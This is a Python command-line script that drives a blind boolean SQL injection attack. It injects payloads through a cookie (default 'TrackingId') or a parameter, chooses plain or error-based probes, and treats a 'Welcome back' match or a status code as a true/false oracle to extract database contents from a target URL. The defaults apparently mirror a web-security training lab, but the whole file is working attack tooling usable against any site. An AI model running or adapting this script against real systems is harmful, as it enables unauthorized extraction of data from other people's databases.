#!/usr/bin/env python3
import argparse

from ..client import Target, base_parser
from . import blind, vectors


def main() -> None:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("--path", default="/")
    ap.add_argument("--cookie", default="TrackingId")
    ap.add_argument("--param")
    ap.add_argument("--inj", help="injection-point prefix (default: current cookie value)")
    ap.add_argument("--expr", default=vectors.DEFAULT_EXPR)
    ap.add_argument("--probe", choices=["plain", "error"], default="plain")
    ap.add_argument("--true-match", default="Welcome back")
    ap.add_argument("--true-status", type=int)
    args = ap.parse_args()
    with Target.from_url(args.url, session=args.session) as target:
        inj = args.inj
        if inj is None:
            inj = target.grab_cookie(args.cookie) if args.cookie else ""
            inj = inj or ""

        def oracle(dialect, cond: str) -> bool:
            if args.probe == "plain":
                payload = vectors.BOOL_PLAIN.format(inj=inj, cond=cond, comment=dialect.comment)
            else:
                payload = vectors.BOOL_ERROR.format(
                    inj=inj, cond=cond, error_expr=dialect.error_expr,
                    from_dual=dialect.from_dual, comment=dialect.comment,
                )
            resp = vectors.send(target, args, payload)
            if args.true_status is not None:
                return resp.status_code == args.true_status
            return args.true_match in resp.text

        blind.run(oracle, args.expr)


if __name__ == "__main__":
    main()
